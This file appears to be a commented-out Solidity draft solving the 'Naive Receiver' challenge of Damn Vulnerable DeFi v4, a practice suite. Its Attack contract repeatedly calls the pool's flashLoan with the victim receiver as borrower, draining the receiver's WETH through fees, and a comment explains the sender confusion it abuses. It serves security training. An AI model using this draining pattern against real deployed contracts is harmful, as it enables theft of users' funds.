// // SPDX-License-Identifier: MIT
// // Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
// pragma solidity >= 0.8.25;

// import {NaiveReceiverPool} from "./NaiveReceiverPool.sol";
// import {WETH} from "solmate/tokens/WETH.sol";
// import {FlashLoanReceiver} from "./FlashLoanReceiver.sol";
// import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

// contract Attack {
//     NaiveReceiverPool public pool;
//     FlashLoanReceiver public receiver;
//     WETH public weth;

//     constructor(address payable _pool, address _receiver) {
//         pool = NaiveReceiverPool(_pool);
//         receiver = FlashLoanReceiver(_receiver);
//         weth = pool.weth();
//     }

//     function attack() external {}

//     // so we are going to maliciously call the ``flashLoan()`` on the pool passing the receiver as the beneficiary. ``flashLoan(IERC3156FlashBorrower receiver, address token, uint256 amount, bytes calldata data) external returns (bool)`` -- from the perspective of the pool, the msg.sender would be the attacker contract but to the receiver, msg.sender will be the pool;

//     function drainReceiverFees(uint256 runs) public {
//         for (uint256 i = 0; i < runs; i++) {
//             pool.flashLoan(IERC3156FlashBorrower(address(receiver)), address(weth), 1e18, "");
//         }
//     }
// }
